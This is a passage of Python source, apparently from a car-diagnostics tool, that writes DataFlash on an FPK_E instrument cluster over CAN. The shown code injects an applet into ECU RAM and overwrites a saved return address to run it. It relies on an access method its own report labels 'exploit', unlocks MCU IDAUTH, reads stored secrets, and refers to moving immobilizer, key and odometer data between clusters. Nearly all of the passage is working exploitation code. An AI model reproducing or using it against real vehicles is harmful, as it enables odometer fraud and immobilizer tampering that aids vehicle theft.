            blk_off = int(job["blk_off"])
            do_erase = bool(job["do_erase"])
            prog_mask = int(job["prog_mask"]) & 0xFFFF
            blk_data = bytes(job["data"])
            if len(blk_data) != 64 or blk_off % 64 != 0 or not (0 <= blk_off <= FPKE_DFLASH_SIZE - 64):
                raise ValueError(f"Invalid DataFlash block job at 0x{blk_off:04X}")

            param = struct.pack("<HHI", blk_off, 1 if do_erase else 0, prog_mask << 16) + blk_data
            status = 0
            fstatr = 0
            for attempt in range(1, max(1, attempts) + 1):
                fpke_write_memory_0x3d(link, src_param, param)
                fpke_write_memory_0x3d(link, saved_ret_addr, app_entry.to_bytes(4, "little"))
                raw_res = fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
                if raw_res[256:260] != b"SCAN":
                    raise RuntimeError(
                        f"DataFlash write applet marker mismatch at 0x{blk_off:04X}: {raw_res[256:260].hex()}"
                    )
                status, fstatr = struct.unpack_from("<II", raw_res, 0)
                if status == 1:
                    break
                if blk_off >= FPKE_DFLASH_ICUS_OFFSET and status in (3, 4):
                    skipped_icus_offsets.append(blk_off)
                    if not warned_icus:
                        warned_icus = True
                        reporter.warning(
                            tr(
                                f"Область DataFlash 0x{FPKE_DFLASH_ICUS_OFFSET:04X}..0xFFFF защищена аппаратным модулем ICU-S2 SHE "
                                f"(FSTATR=0x{fstatr:08X}) — блоки ICU-S2 пропущены без модификации.",
                                f"DataFlash region 0x{FPKE_DFLASH_ICUS_OFFSET:04X}..0xFFFF is hardware-locked by ICU-S2 SHE "
                                f"(FSTATR=0x{fstatr:08X}) — skipping ICU-S2 blocks safely.",
                            )
                        )
                    break
                if status == 4 and not do_erase and attempt < attempts:
                    busy_retries += 1
                    do_erase = True
                    prog_mask = (
                        int(
                            job.get(
                                "target_mask16",
                                sum(
                                    (1 << w)
                                    for w in range(16)
                                    if blk_data[w * 4 : (w + 1) * 4] != b"\xff\xff\xff\xff"
                                ),
                            )
                        )
                        | prog_mask
                    ) & 0xFFFF
                    param = struct.pack("<HHI", blk_off, 1, prog_mask << 16) + blk_data
                    time.sleep(retry_delay)
                    continue
                if status == 6 and attempt < attempts:
                    busy_retries += 1
                    time.sleep(retry_delay)
                    continue
                err_lbl = {3: "ERSERR (erase failed)", 4: "PRGERR (program failed)", 6: "EEL_BUSY (FENTRYR != 0)"}.get(
                    status,
                    f"status={status}",
                )
                raise RuntimeError(
                    tr(
                        f"Ошибка записи DataFlash по смещению 0x{blk_off:04X}: {err_lbl} (FSTATR=0x{fstatr:08X}).",
                        f"DataFlash write error at offset 0x{blk_off:04X}: {err_lbl} (FSTATR=0x{fstatr:08X}).",
                    )
                )

            if status == 1:
                if do_erase:
                    erased_cnt += 1
                words_cnt += bin(prog_mask).count("1")
            reporter.progress(idx + 1, len(block_jobs), unit="blk", detail=f"0xFF20{blk_off:04X}")

    if not guard_state.get("ram_restored"):
        raise RuntimeError("Failed to restore applet RAM after DataFlash write")
    return {
        "blocks_written": len(block_jobs) - len(skipped_icus_offsets),
        "blocks_erased": erased_cnt,
        "words_programmed": words_cnt,
        "busy_retries": busy_retries,
        "skipped_icus_offsets": skipped_icus_offsets,
        "payload_sha256": hashlib.sha256(wr_payload).hexdigest(),
        "ram_restored": True,
    }


def fpke_trigger_swresa_reset(
    link: FpkeCanLink,
    *,
    wake_seconds: float = 1.2,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Trigger immediate hardware `SWRESA` reset (`0xFFF80A04`) so `R_EEL_Startup` + `NvM_ReadAll` reloads DataFlash without `NvM_WriteAll`."""
    prof = _refine_link_profile_from_stack(link)
    app_entry = int(prof["applet_entry"])
    saved_ret_addr = int(prof["saved_return"])
    exp_caller_ret = int(prof["caller_return"]).to_bytes(4, "little")
    cur_saved_ret = fpke_read_memory_0x23(link, saved_ret_addr, 4)
    if cur_saved_ret != exp_caller_ret and _scan_live_saved_return(link, prof) is not None:
        prof = _resolve_link_profile(link)
        saved_ret_addr = int(prof["saved_return"])
        cur_saved_ret = exp_caller_ret
    if cur_saved_ret != exp_caller_ret:
        raise RuntimeError(
            f"Unexpected saved return at 0x{saved_ret_addr:08X} before SWRESA reset: "
            f"{cur_saved_ret.hex()} (expected {exp_caller_ret.hex()})"
        )
    rst_payload = build_fpke_swresa_reset_applet()
    fpke_write_memory_0x3d(link, app_entry, rst_payload)
    trigger_req = (
        b"\x3d\x44"
        + saved_ret_addr.to_bytes(4, "big")
        + (4).to_bytes(4, "big")
        + app_entry.to_bytes(4, "little")
    )
    with contextlib.suppress(Exception):
        link.send_uds(trigger_req)
        link.receive_uds(timeout=0.25)
    link.level8_active = False
    link._stack_profile_verified = False
    link._resolved_saved_return = None

    if wake_seconds > 0:
        time.sleep(min(1.5, max(0.05, wake_seconds * 0.35)))
    link.start_keepalive()
    if wake_seconds > 0:
        time.sleep(min(0.8, max(0.02, wake_seconds * 0.2)))

    live_ident: list[dict[str, str]] = []
    with contextlib.suppress(Exception):
        link.request_uds(b"\x10\x01", 0x50, timeout=1.5)
        for did, ru_l, en_l, is_hex in (
            (0xF187, "Номер детали", "Part number", False),
            (0xF190, "VIN", "VIN", False),
            (0x0600, "Кодирование", "Coding", True),
        ):
            with contextlib.suppress(Exception):
                resp = link.request_uds(struct.pack(">BH", 0x22, did), 0x62, timeout=1.2)
                raw_v = resp[3:]
                val = raw_v.hex().upper() if is_hex else raw_v.decode("latin1", errors="replace").strip("\x00 ")
                live_ident.append({"did": f"{did:04X}", "label_ru": ru_l, "label_en": en_l, "value": val})
    reporter.info(
        tr(
            "Аппаратный перезапуск приборной панели (SWRESA) выполнен — обновлённые данные загружены в ОЗУ.",
            "Hardware cluster reset (SWRESA) completed — updated DataFlash records loaded into RAM.",
        )
    )
    return {
        "method": "swresa_0xfff80a04",
        "payload_sha256": hashlib.sha256(rst_payload).hexdigest(),
        "ident_after": live_ident,
    }


def can_fpke_write_dflash(
    port: str,
    candidate_dflash: bytes | Path,
    *,
    interface: str = "slcan",
    base_dflash: bytes | Path | None = None,
    cflash_bytes: bytes | None = None,
    session_dir: Path | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    full_rewrite: bool = False,
    allow_foreign: bool = False,
    reset_after: bool = True,
    sw_profile: str | None = None,
    keep_open: bool = True,
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Write modified FPK_E DataFlash changes or a full 64 KiB DataFlash backup over CAN with hardware Blank-Check & readback verification.

    Workflow:
      1. Establishes or reuses vendor level 8 (`0xFEDF3113 = 8`).
      2. Reads Extra Area (`0xFF300000`), unlocks hardware `IDAUTH` (`IDST == 0`), and saves a live 64 KiB `Dflash_before.bin` backup.
      3. Refuses foreign-cluster dumps (`FD11` identity mismatch) unless `allow_foreign=True`.
      4. In smart EEL mode (`base_dflash` provided and `not full_rewrite`), extracts semantic EEL updates, blank-checks
         `VB_head` & `VB_next` on live hardware, and appends records into blank cells with **zero flash erases** (`do_erase=0`).
         In `full_rewrite` / backup restore mode, blank-checks all 64 KiB and writes changed 64B blocks.
      5. Verifies every written block via hardware Blank-Check readback (`BCST` + bytes) and full 64 KiB `Dflash_readback.bin`.
      6. Relocks `IDAUTH` and triggers immediate `SWRESA` hardware reset so `NvM_ReadAll` loads the new records without
         `NvM_WriteAll` overwriting them from stale RAM.
    """
    from contitool.can.workflows import default_session_dir
    from contitool.core.kombi import is_kombi_dflash

    verify_fpke_self_tests()
    cand_path = Path(candidate_dflash) if isinstance(candidate_dflash, (str, Path)) else None
    cand_bytes = cand_path.read_bytes() if cand_path is not None else bytes(candidate_dflash)
    if is_kombi_dflash(cand_bytes):
        raise ValueError(
            tr(
                "Обнаружен дамп приборной панели Kombi VDD (0310 / 2220), а не FPK_E. "
                "Запись дампа Kombi VDD в FPK_E заблокирована.",
                "Detected a Kombi VDD (0310 / 2220) dump rather than FPK_E. "
                "Refusing to write a Kombi VDD dump into an FPK_E cluster.",
            )
        )
    if len(cand_bytes) != FPKE_DFLASH_SIZE or not is_fpke_dflash(cand_bytes):
        raise ValueError(
            tr(
                f"Некорректный образ DataFlash FPK_E ({len(cand_bytes)} Б): требуется валидный дамп 65 536 байт с пулом EEL T01.",
                f"Invalid FPK_E DataFlash image ({len(cand_bytes)} B): expected a valid 65,536-byte EEL T01 dump.",
            )
        )
    base_bytes = (
        Path(base_dflash).read_bytes()
        if isinstance(base_dflash, (str, Path))
        else (bytes(base_dflash) if base_dflash is not None else None)
    )
    inferred_sw = fpke_infer_backup_sw_profile(cand_bytes, path=cand_path, cflash_bytes=cflash_bytes)

    out_dir = session_dir or default_session_dir(None, "fpke_write")
    out_dir.mkdir(parents=True, exist_ok=True)
    before_path = out_dir / "Dflash_before.bin"
    readback_path = out_dir / "Dflash_readback.bin"
    dflash_path = out_dir / "Dflash.bin"
    extra_path = out_dir / "ExtraArea.bin"
    report_path = out_dir / "fpke_write_report.json"
    can_log_path = out_dir / "fpke.can.log"

    total_steps = 6 if reset_after else 5
    started = time.monotonic()

    with _managed_fpke_session(
        port,
        interface=interface,
        log_path=out_dir / "can.jsonl",
        bus=bus,
        keep_open=keep_open and not via_gateway,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        needs_level8=True,
        sw_profile=sw_profile,
        fallback_sw_profile=inferred_sw,
        reporter=reporter,
    ) as (link, bridged):
        eff_wake = min(wake_seconds, 2.0) if bridged else wake_seconds
        idauth_unlocked = False
        try:
            # Step 1: Level 8 access
            reporter.step(1, total_steps, tr("Проверка доступа уровня 8 по CAN", "Checking level 8 CAN access"))
            access_info = _ensure_session_with_profile_fallback(
                link,
                frame_delay=frame_delay,
                wake_seconds=eff_wake,
                reporter=reporter,
            )
            _check_fpke_link_support(link, reporter=reporter)

            # Step 2: Extra Area + IDAUTH unlock + live Dflash_before.bin backup
            reporter.step(
                2,
                total_steps,
                tr(
                    "Разблокировка IDAUTH и резервное чтение текущего DataFlash (64 КБ)",
                    "Unlocking IDAUTH & backing up live DataFlash (64 KB)",
                ),
            )
            extra_bytes, extra_meta = _read_verified_extra_area(link, label="Extra Area", reporter=reporter)
            atomic_write(extra_path, extra_bytes)
            extra_info = analyze_fpke_extra_area(extra_bytes)
            candidate_idcode = bytes(extra_bytes[0x50:0x60])

            idst_before = fpke_read_memory_0x23(link, IDST_ADDR, 4)
            idst_after = fpke_idauth(link, candidate_idcode)
            if idst_after != b"\x00\x00\x00\x00":
                raise RuntimeError(
                    tr(
                        f"Аппаратный IDAUTH отклонил IDCODE приборной панели (IDST={idst_after.hex()}). Запись отменена.",
                        f"Hardware IDAUTH rejected cluster IDCODE (IDST={idst_after.hex()}). Write aborted.",
                    )
                )
            idauth_unlocked = True

            dflash_before_raw, before_meta = _read_verified_dflash(
                link,
                use_stream=False,
                label="DataFlash (backup)",
                reporter=reporter,
            )
            eff_cflash: bytes | dict[str, Any] | None = (
                cflash_bytes if cflash_bytes is not None else _probe_live_cflash_eel_layout(link)
            )
            dflash_before, _ = normalize_fpke_dflash_for_faci(dflash_before_raw, eff_cflash)
            atomic_write(before_path, dflash_before)
            before_info = analyze_fpke_dflash(dflash_before, eff_cflash)
            cand_info = analyze_fpke_dflash(cand_bytes, eff_cflash)

            # Foreign cluster safety check (FD11 identifier & vendor keys in EEL 0x63, or sibling ExtraArea IDCODE on recovery)
            live_fd11 = before_info.get("fd11_identifier")
            cand_fd11 = cand_info.get("fd11_identifier")
            if live_fd11 and (not cand_fd11 or live_fd11 != cand_fd11) and not allow_foreign:
                raise RuntimeError(
                    tr(
                        f"Отказано в прямой записи чужого дампа DataFlash: идентификатор FD11 в дампе ({cand_fd11 or 'отсутствует'}) "
                        f"не совпадает с подключённой приборной панелью ({live_fd11}). "
                        "Для переноса иммо, ключей, пробега и CP используйте вкладку «Перенос из донора».",
                        f"Refusing to write a foreign cluster DataFlash dump directly: candidate FD11 ({cand_fd11 or 'missing'}) "
                        f"does not match connected cluster ({live_fd11}). "
                        "Use the “Donor transfer” tab to transfer immo, keys, odometer, and CP safely.",
                    )
                )
            if not live_fd11 and cand_path is not None and not allow_foreign:
                sibling_extra = cand_path.parent / "ExtraArea.bin"
                if sibling_extra.is_file():
                    sib_raw = b""
                    with contextlib.suppress(OSError):
                        sib_raw = sibling_extra.read_bytes()
                    if len(sib_raw) >= 0x60:
                        sib_idcode = bytes(sib_raw[0x50:0x60])
                        if sib_idcode != b"\xff" * 16 and sib_idcode != candidate_idcode:
                            raise RuntimeError(
                                tr(
                                    "Отказано в записи чужого бэкапа DataFlash: IDCODE процессора в папке бэкапа "
                                    "не совпадает с подключённой приборной панелью.",
                                    "Refusing to write a foreign DataFlash backup: MCU IDCODE in the backup folder "
                                    "does not match the connected instrument cluster.",
                                )
                            )

            # Step 3: Hardware Blank-Check & differential block job calculation
            reporter.step(
                3,
                total_steps,
                tr(
                    "Аппаратный Blank-Check и расчёт изменяемых блоков DataFlash",
                    "Hardware Blank-Check & calculating DataFlash block updates",
                ),
            )
            lay = fpke_eel_layout(eff_cflash, dflash_before)
            vb_sz = lay["vb"]
            n_vb = lay["n_vb"]
            pool_end = lay["base"] + n_vb * vb_sz

            ref_base = base_bytes if base_bytes is not None else dflash_before
            change_summary = summarize_fpke_dflash_changes(ref_base, cand_bytes, eff_cflash)
            eel_updates = extract_fpke_eel_updates(ref_base, cand_bytes, eff_cflash)
            ref_clean_df, ref_mask = normalize_fpke_dflash_for_faci(ref_base, eff_cflash)
            cand_clean_df, cand_mask = normalize_fpke_dflash_for_faci(cand_bytes, eff_cflash)
            can_smart_append_without_base = False
            if base_bytes is None and not full_rewrite and eel_updates:
                cand_lay = fpke_eel_layout(eff_cflash, cand_bytes)
                if cand_lay["base"] == lay["base"] and cand_lay["vb"] == vb_sz and cand_lay["n_vb"] == n_vb and cand_lay["ids"] == lay["ids"]:
                    _, live_latest_ids = eel_parse_pool(lay, ref_clean_df, ref_mask)
                    _, cand_latest_ids = eel_parse_pool(cand_lay, cand_clean_df, cand_mask)
                    if live_latest_ids and set(live_latest_ids).issubset(set(cand_latest_ids)):
                        can_smart_append_without_base = True
            has_eel_append = (
                (not full_rewrite)
                and bool(eel_updates)
                and (
                    bool(change_summary.get("eel_pool_append_only") or change_summary.get("is_pure_eel_update"))
                    or can_smart_append_without_base
                )
            )
            eel_pool_unchanged = (
                (not full_rewrite)
                and (not eel_updates)
                and ref_clean_df[:pool_end] == cand_clean_df[:pool_end]
                and ref_mask[:pool_end] == cand_mask[:pool_end]
            )
            tail_diff_128_offsets = [
                off
                for off in range(pool_end, FPKE_DFLASH_ICUS_OFFSET, 128)
                if ref_clean_df[off : off + 128] != cand_clean_df[off : off + 128]
                or ref_mask[off : off + 128] != cand_mask[off : off + 128]
            ]
            use_smart_eel = has_eel_append and not tail_diff_128_offsets
            use_smart_tail = eel_pool_unchanged and bool(tail_diff_128_offsets)
            use_smart_both = has_eel_append and bool(tail_diff_128_offsets)

            if use_smart_eel or use_smart_tail or use_smart_both:
                if use_smart_both:
                    write_mode = "smart_eel_and_tail"
                elif use_smart_eel:
                    write_mode = "smart_eel_append"
                else:
                    write_mode = "smart_tail_update"

                if link.interface in FPKE_NATIVE_INTERFACES:
                    # Single 64 KiB FACI Blank-Check pass (~6.5 s): faster than multiple applet round-trips and
                    # guarantees Dflash_before.bin + all 28 VBs carry exact hardware BCST.
                    live_clean_df, live_mask = fpke_read_dflash_blank_checked(
                        link,
                        offset=0,
                        length=FPKE_DFLASH_SIZE,
                        cpu_dflash=dflash_before_raw,
                        reporter=reporter,
                    )
                    dflash_before = live_clean_df
                    atomic_write(before_path, dflash_before)
                    live_clean_mut = bytearray(live_clean_df)
                    live_mask_mut = bytearray(live_mask)
                    blocks_live, _ = eel_parse_pool(lay, live_clean_df, live_mask)
                    if (use_smart_eel or use_smart_both) and not any(b["state"] == "active" for b in blocks_live):
                        raise RuntimeError("No active EEL virtual blocks found in live DataFlash pool")
                    scanned_eel_offsets: set[int] = (
                        set(range(lay["base"], pool_end, 64)) if (use_smart_eel or use_smart_both) else set()
                    )
                    scanned_tail_offsets: set[int] = {
                        o for t_off in tail_diff_128_offsets for o in (t_off, t_off + 64)
                    }
                else:
                    live_clean_df, live_mask = normalize_fpke_dflash_for_faci(dflash_before_raw, eff_cflash)
                    live_clean_mut = bytearray(live_clean_df)
                    live_mask_mut = bytearray(live_mask)
                    scanned_eel_offsets = set()
                    scanned_tail_offsets = set()

                    if use_smart_eel or use_smart_both:
                        blocks_live, _ = eel_parse_pool(lay, live_clean_df, live_mask)
                        active_nums = {b["vb"] for b in blocks_live if b["state"] == "active"}
                        ring_start = 0
                        if 0 in active_nums and (n_vb - 1) in active_nums and len(active_nums) < n_vb:
                            ring_start = n_vb - 1
                            while ((ring_start - 1) % n_vb) in active_nums:
                                ring_start = (ring_start - 1) % n_vb
                        active_sorted = sorted(
                            (b for b in blocks_live if b["state"] == "active"),
                            key=lambda blk: (blk["ec"] or 0, (blk["vb"] - ring_start) % n_vb),
                        )
                        if not active_sorted:
                            raise RuntimeError("No active EEL virtual blocks found in live DataFlash pool")
                        head_vb = active_sorted[-1]["vb"]
                        scan_vbs = [head_vb, (head_vb + 1) % n_vb, (head_vb + 2) % n_vb]
                        for v_idx in scan_vbs:
                            vb_off = lay["base"] + v_idx * vb_sz
                            bc_slice, bc_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=vb_off,
                                length=vb_sz,
                                cpu_dflash=dflash_before_raw,
                                reporter=reporter,
                            )
                            live_clean_mut[vb_off : vb_off + vb_sz] = bc_slice
                            live_mask_mut[vb_off : vb_off + vb_sz] = bc_mask
                            for bo in range(vb_off, vb_off + vb_sz, 64):
                                scanned_eel_offsets.add(bo)
                        blocks_live, _ = eel_parse_pool(lay, bytes(live_clean_mut), live_mask_mut)
                        # If hardware Blank-Check revealed `(head_vb + 1)` is also active, scan the whole pool so we
                        # never overwrite a live VB.
                        if blocks_live[(head_vb + 1) % n_vb]["state"] == "active":
                            full_bc_df, full_bc_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=lay["base"],
                                length=n_vb * vb_sz,
                                cpu_dflash=dflash_before_raw,
                                reporter=reporter,
                            )
                            live_clean_mut[lay["base"] : pool_end] = full_bc_df
                            live_mask_mut[lay["base"] : pool_end] = full_bc_mask
                            scanned_eel_offsets = set(range(lay["base"], pool_end, 64))
                            blocks_live, _ = eel_parse_pool(lay, bytes(live_clean_mut), live_mask_mut)

                    if use_smart_tail or use_smart_both:
                        for t_off in tail_diff_128_offsets:
                            bc_slice, bc_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=t_off,
                                length=128,
                                cpu_dflash=dflash_before_raw,
                                reporter=reporter,
                            )
                            live_clean_mut[t_off : t_off + 128] = bc_slice
                            live_mask_mut[t_off : t_off + 128] = bc_mask
                            scanned_tail_offsets.add(t_off)
                            scanned_tail_offsets.add(t_off + 64)

                    dflash_before = bytes(live_clean_mut)
                    atomic_write(before_path, dflash_before)

                live_clean_df = bytes(live_clean_mut)
                live_mask = live_mask_mut
                target_clean_mut = bytearray(live_clean_df)
                target_mask_mut = bytearray(live_mask)

                if use_smart_eel or use_smart_both:
                    synth_before_mask = eel_faci_word_mask(lay, live_clean_df)
                    appended_df = eel_append_records(live_clean_df, eel_updates, eff_cflash)
                    eel_target_clean, eel_target_mask = normalize_fpke_dflash_for_faci(appended_df, eff_cflash)
                    blocks_after, _ = eel_parse_pool(lay, eel_target_clean, eel_target_mask)
                    newly_activated_vbs = {
                        v_idx
                        for v_idx in range(n_vb)
                        if blocks_live[v_idx]["state"] != "active" and blocks_after[v_idx]["state"] == "active"
                    }
                    # Check if rollover touched any VB outside `scanned_eel_offsets` and blank-check it as well
                    for v_idx in range(n_vb):
                        vb_off = lay["base"] + v_idx * vb_sz
                        if vb_off in scanned_eel_offsets:
                            continue
                        if (
                            v_idx in newly_activated_vbs
                            or eel_target_clean[vb_off : vb_off + vb_sz] != live_clean_df[vb_off : vb_off + vb_sz]
                            or eel_target_mask[vb_off : vb_off + vb_sz] != synth_before_mask[vb_off : vb_off + vb_sz]
                        ):
                            bc_slice, bc_mask = fpke_read_dflash_blank_checked(
                                link,
                                offset=vb_off,
                                length=vb_sz,
                                cpu_dflash=dflash_before_raw,
                                reporter=reporter,
                            )
                            live_clean_mut[vb_off : vb_off + vb_sz] = bc_slice
                            live_mask_mut[vb_off : vb_off + vb_sz] = bc_mask
                            target_clean_mut[vb_off : vb_off + vb_sz] = bc_slice
                            target_mask_mut[vb_off : vb_off + vb_sz] = bc_mask
                            for bo in range(vb_off, vb_off + vb_sz, 64):
                                scanned_eel_offsets.add(bo)
                    live_clean_df = bytes(live_clean_mut)
                    live_mask = live_mask_mut
                    dflash_before = live_clean_df
                    atomic_write(before_path, dflash_before)
                    # Apply all newly added, newly erased (invalid VB rollover), or modified EEL words while
                    # preserving exact hardware BCST on untouched words inside already-active VBs.
                    for bo in scanned_eel_offsets:
                        v_idx = (bo - lay["base"]) // vb_sz
                        in_new_vb = v_idx in newly_activated_vbs
                        for w in range(16):
                            pos = bo + w * 4
                            before_prog = any(synth_before_mask[pos : pos + 4])
                            after_prog = any(eel_target_mask[pos : pos + 4])
                            word_changed = in_new_vb or (before_prog != after_prog) or (
                                after_prog and eel_target_clean[pos : pos + 4] != live_clean_df[pos : pos + 4]
                            )
                            if word_changed:
                                target_mask_mut[pos : pos + 4] = eel_target_mask[pos : pos + 4]
                                target_clean_mut[pos : pos + 4] = eel_target_clean[pos : pos + 4]

                if use_smart_tail or use_smart_both:
                    # Treat .FBL_RSAKEY (0xED00..0xED7F) as an atomic 128-byte logical field if any byte in it changed,
                    # while preserving exact hardware BCST on untouched words elsewhere in scanned tail slices so
                    # CPU-read floating-gate noise in erased cells is never programmed.
                    rsa_off = FPKE_DFLASH_FBL_RSAKEY_OFFSET
                    rsa_end = rsa_off + FPKE_DFLASH_FBL_RSAKEY_SIZE
                    rsa_changed = (
                        ref_clean_df[rsa_off:rsa_end] != cand_clean_df[rsa_off:rsa_end]
                        or ref_mask[rsa_off:rsa_end] != cand_mask[rsa_off:rsa_end]
                    )
                    for t_off in tail_diff_128_offsets:
                        for pos in range(t_off, t_off + 128, 4):
                            in_changed_rsa = rsa_changed and (rsa_off <= pos < rsa_end)
                            word_changed = (
                                ref_clean_df[pos : pos + 4] != cand_clean_df[pos : pos + 4]
                                or ref_mask[pos : pos + 4] != cand_mask[pos : pos + 4]
                            )
                            if in_changed_rsa or word_changed:
                                target_clean_mut[pos : pos + 4] = cand_clean_df[pos : pos + 4]
                                target_mask_mut[pos : pos + 4] = cand_mask[pos : pos + 4]

                target_clean_df = bytes(target_clean_mut)
                target_mask = target_mask_mut
                scanned_blk_offsets = scanned_eel_offsets | scanned_tail_offsets
                block_jobs = _build_faci_block_jobs(
                    live_clean_df,
                    live_mask,
                    target_clean_df,
                    target_mask,
                    vb_size=vb_sz,
                    pool_end=pool_end,
                    only_offsets=scanned_blk_offsets,
                )
            else:
                write_mode = "full_blank_checked_diff"
                target_clean_df, target_mask = normalize_fpke_dflash_for_faci(cand_bytes, eff_cflash)
                # The CPU-read backup already tells how many blocks change: refuse before the 64 KB blank-check
                est_clean_df, est_mask = normalize_fpke_dflash_for_faci(dflash_before_raw, eff_cflash)
                _refuse_slow_adapter_write(link.interface, len(_build_faci_block_jobs(
                    est_clean_df, est_mask, target_clean_df, target_mask, vb_size=vb_sz, pool_end=pool_end
                )))
                live_clean_df, live_mask = fpke_read_dflash_blank_checked(
                    link,
                    offset=0,
                    length=FPKE_DFLASH_SIZE,
                    cpu_dflash=dflash_before_raw,
                    reporter=reporter,
                )
                dflash_before = live_clean_df
                atomic_write(before_path, dflash_before)
                block_jobs = _build_faci_block_jobs(
                    live_clean_df,
                    live_mask,
                    target_clean_df,
                    target_mask,
                    vb_size=vb_sz,
                    pool_end=pool_end,
                )

            _refuse_slow_adapter_write(link.interface, len(block_jobs))

            # Step 4: Uninterruptible FACI Erase/Program
            reporter.step(
                4,
                total_steps,
                tr(
                    f"Запись в DataFlash ({len(block_jobs)} бл. по 64 Б)",
                    f"Writing to DataFlash ({len(block_jobs)} × 64 B blocks)",
                ),
            )
            if block_jobs:
                reporter.info(
                    tr(
                        "Идёт аппаратная запись DataFlash (RV40F FACI) — НЕ отключайте питание приборной панели!",
                        "Hardware DataFlash write (RV40F FACI) in progress — DO NOT disconnect cluster power!",
                    )
                )
                with reporter.uninterruptible():
                    write_stats = fpke_write_dflash_blocks_in_session(link, block_jobs, reporter=reporter)
            else:
                write_stats = {
                    "blocks_written": 0,
                    "blocks_erased": 0,
                    "words_programmed": 0,
                    "busy_retries": 0,
                    "ram_restored": True,
                }
                reporter.info(
                    tr(
                        "Все целевые данные уже записаны в DataFlash приборной панели (0 изменённых блоков).",
                        "All target data is already present in cluster DataFlash (0 blocks changed).",
                    )
                )

            # Step 5: Hardware Blank-Check & Full 64 KB Readback Verification
            reporter.step(
                5,
                total_steps,
                tr(
                    "Контрольное чтение и побайтовая верификация DataFlash",
                    "Readback & byte-for-byte DataFlash verification",
                ),
            )
            skipped_icus_set = {int(x) for x in (write_stats.get("skipped_icus_offsets") or ())}
            final_jobs_by_off: dict[int, dict[str, Any]] = {}
            for j in block_jobs:
                bo_j = int(j["blk_off"])
                if bo_j not in skipped_icus_set:
                    final_jobs_by_off[bo_j] = j
            verified_pages: set[int] = {bo & ~0x7F for bo in final_jobs_by_off}
            for page_off in sorted(verified_pages):
                rb_slice, rb_mask = fpke_read_dflash_blank_checked(
                    link,
                    offset=page_off,
                    length=128,
                    cpu_dflash=None,
                    reporter=reporter,
                )
                for bo, j in sorted(final_jobs_by_off.items()):
                    if not (page_off <= bo < page_off + 128):
                        continue
                    rel_bo = bo - page_off
                    got_64 = rb_slice[rel_bo : rel_bo + 64]
                    exp_64 = bytes(j["data"])
                    got_m16 = sum((1 << w) for w in range(16) if any(rb_mask[rel_bo + w * 4 : rel_bo + w * 4 + 4]))
                    exp_m16 = int(j["target_mask16"])
                    if got_64 != exp_64 or got_m16 != exp_m16:
                        raise RuntimeError(
                            tr(
                                f"Ошибка верификации блока DataFlash 0x{bo:04X}: BCST=0x{got_m16:04X} (ожидался 0x{exp_m16:04X}).",
                                f"DataFlash block verification failed at 0x{bo:04X}: BCST=0x{got_m16:04X} (expected 0x{exp_m16:04X}).",
                            )
                        )

            dflash_readback, readback_meta = _read_verified_dflash(
                link,
                use_stream=False,
                label="DataFlash (verify)",
                reporter=reporter,
            )
            dflash_readback = _apply_dflash_hardware_blank_check(
                link,
                dflash_readback,
                readback_meta,
                cflash_bytes=eff_cflash,
                reporter=reporter,
            )
            atomic_write(readback_path, dflash_readback)
            atomic_write(dflash_path, dflash_readback)

            # Verify every updated EEL record in the full 64 KB readback image
            lay_rb = fpke_eel_layout(eff_cflash, dflash_readback)
            for ident, expected_rec in eel_updates.items():
                got_rec, got_src = eel_read_record_any(lay_rb, dflash_readback, ident)
                if got_src.get("generation") != "current" or got_rec != expected_rec:
                    raise RuntimeError(
                        tr(
                            f"Контрольная проверка записи EEL 0x{ident:02X} после чтения DataFlash не пройдена!",
                            f"Post-write verification failed for EEL record 0x{ident:02X} in DataFlash readback!",
                        )
                    )

            idst_relock = fpke_idauth(link, b"\x00" * 16)
            idauth_unlocked = False

            # Step 6: Immediate SWRESA hardware reset so R_EEL_Startup + NvM_ReadAll loads new records into RAM
            reset_info: dict[str, Any] | None = None
            if reset_after and int(write_stats.get("blocks_written", 0)) > 0:
                reporter.step(
                    6,
                    total_steps,
                    tr(
                        "Аппаратный перезапуск панели приборов (SWRESA) и проверка данных в ОЗУ",
                        "Hardware cluster reset (SWRESA) & live RAM verification",
                    ),
                )
                reset_info = fpke_trigger_swresa_reset(link, wake_seconds=eff_wake, reporter=reporter)

            prof = _resolve_link_profile(link)
            readback_secrets = analyze_fpke_dflash(dflash_readback, eff_cflash)
            elapsed_s = round(time.monotonic() - started, 3)
            report: dict[str, Any] = {
                "ok": True,
                "target": prof["target_label"],
                "sw_profile": prof["name"],
                "timestamp_utc": datetime.now(timezone.utc).isoformat(),
                "port": port,
                "interface": interface,
                "via_gateway": bool(via_gateway),
                "gateway_bridged": bool(bridged),
                "mode": write_mode,
                "elapsed_s": elapsed_s,
                "blocks_written": write_stats["blocks_written"],
                "blocks_erased": write_stats["blocks_erased"],
                "words_programmed": write_stats["words_programmed"],
                "busy_retries": write_stats["busy_retries"],
                "changed_eel_ids": change_summary["changed_eel_ids"],
                "short_summary": change_summary["short_summary"],
                "summary_lines": change_summary["lines"],
                "dflash_before_sha256": hashlib.sha256(dflash_before).hexdigest(),
                "dflash_readback_sha256": hashlib.sha256(dflash_readback).hexdigest(),
                "dflash_before_path": str(before_path),
                "dflash_readback_path": str(readback_path),
                "dflash_path": str(dflash_path),
                "extra_path": str(extra_path),
                "session_dir": str(out_dir),
                "exploit": access_info,
                "idauth": {
                    "candidate_idcode": candidate_idcode.hex(),
                    "accepted": True,
                    "idst_before": idst_before.hex(),
                    "idst_after_idcode": idst_after.hex(),
                    "idst_after_relock": idst_relock.hex(),
                },
                "extra_area": extra_info,
                "extra": extra_meta,
                "before_read": before_meta,
                "readback_read": readback_meta,
                "secrets": readback_secrets,
                "reset": reset_info,
                "ident": (reset_info or {}).get("ident_after") or [],
            }
            atomic_write(report_path, (json.dumps(report, indent=2, ensure_ascii=False) + "\n").encode("utf-8"))
            reporter.success(
                tr(
                    f"Запись DataFlash успешно завершена и проверена ({write_stats['blocks_written']} бл., "
                    f"стёрто {write_stats['blocks_erased']}, {elapsed_s:.1f} с).",
